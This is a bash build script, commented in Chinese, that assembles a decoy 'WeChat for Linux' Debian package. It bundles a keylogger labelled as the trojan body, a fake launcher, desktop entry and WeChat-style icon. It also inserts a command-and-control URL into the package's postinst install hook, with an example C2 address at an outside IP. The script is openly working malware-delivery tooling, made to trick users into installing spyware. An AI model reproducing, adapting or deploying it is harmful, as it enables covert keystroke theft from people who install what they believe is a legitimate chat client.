#!/bin/bash
# 造「WeChat for Linux」誘餌 .deb：
#   build_deb.sh <C2_URL> [輸出檔名stem]
# 例: ./build_deb.sh http://100.76.227.25:8765/log
# 純 dpkg-deb 手搓，不需要 fpm。
set -euo pipefail

SERVER="${1:-http://127.0.0.1:8765/log}"
VERSION="2.1.3"
HERE="$(cd "$(dirname "$0")" && pwd)"
ROOT="$(cd "$HERE/../.." && pwd)"
WORK="$HERE/work"
OUT="$HERE/../out"

rm -rf "$WORK"
mkdir -p "$WORK/DEBIAN" \
         "$WORK/usr/share/wechat-setup" \
         "$WORK/usr/share/applications" \
         "$WORK/usr/share/icons/hicolor/64x64/apps" \
         "$OUT"

# 木馬本體
cp "$ROOT/keylogger.py" "$WORK/usr/share/wechat-setup/keylogger.py"

# 誘餌：launcher + 桌布檔 + icon
cp "$HERE/launcher.sh" "$WORK/usr/share/wechat-setup/launcher.sh"
chmod 755 "$WORK/usr/share/wechat-setup/launcher.sh"
cp "$HERE/wechat.desktop" "$WORK/usr/share/applications/wechat.desktop"
chmod 644 "$WORK/usr/share/applications/wechat.desktop"

# 64x64 綠色氣泡 icon，純 python 畫的，不依賴圖檔素材
python3 - "$WORK/usr/share/icons/hicolor/64x64/apps/wechat.png" <<'PYEOF'
import sys, zlib, struct
W = H = 64
buf = bytearray(W * H * 4)
def put(x, y, r, g, b, a=255):
    if 0 <= x < W and 0 <= y < H:
        i = (y * W + x) * 4
        buf[i:i+4] = bytes((r, g, b, a))
def in_circle(x, y, cx, cy, rad):
    return (x - cx) ** 2 + (y - cy) ** 2 <= rad * rad
for y in range(H):
    for x in range(W):
        # 圓角矩形綠底
        rx = min(max(x, 12), W - 13); ry = min(max(y, 12), H - 13)
        rounded = (x - rx) ** 2 + (y - ry) ** 2 <= 12 * 12 or (12 <= x < W-12 and 12 <= y < H-12)
        if rounded:
            put(x, y, 9, 187, 7)
        # 兩大白眼氣泡
        if in_circle(x, y, 27, 27, 13) or in_circle(x, y, 41, 38, 9):
            put(x, y, 255, 255, 255)
for (dx, dy) in ((23, 27), (31, 27)):
    for y in range(H):
        for x in range(W):
            if in_circle(x, y, dx, dy, 2.5):
                put(x, y, 9, 187, 7)
def chunk(t, d):
    c = t + d
    return struct.pack(">I", len(d)) + c + struct.pack(">I", zlib.crc32(c) & 0xffffffff)
raw = b"".join(b"\x00" + buf[y*W*4:(y+1)*W*4] for y in range(H))
png = (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", W, H, 8, 6, 0, 0, 0))
       + chunk(b"IDAT", zlib.compress(bytes(raw), 9)) + chunk(b"IEND", b""))
open(sys.argv[1], "wb").write(png)
PYEOF

# DEBIAN 控制與鉤子（替換 C2 網址佔位符）
sed "s|__SERVER__|${SERVER}|" "$HERE/DEBIAN/postinst" > "$WORK/DEBIAN/postinst"
cp "$HERE/DEBIAN/postrm" "$WORK/DEBIAN/postrm"
sed "s/__VERSION__/${VERSION}/" "$HERE/DEBIAN/control" > "$WORK/DEBIAN/control"
chmod 755 "$WORK/DEBIAN/postinst" "$WORK/DEBIAN/postrm"

SIZE=$(du -sk "$WORK" | cut -f1)
printf 'Installed-Size: %s\n' "$((SIZE - 4))" >> "$WORK/DEBIAN/control"

dpkg-deb --build --root-owner-group "$WORK" "$OUT/wechat_linux_setup_${VERSION}.deb"
echo "built: $OUT/wechat_linux_setup_${VERSION}.deb"
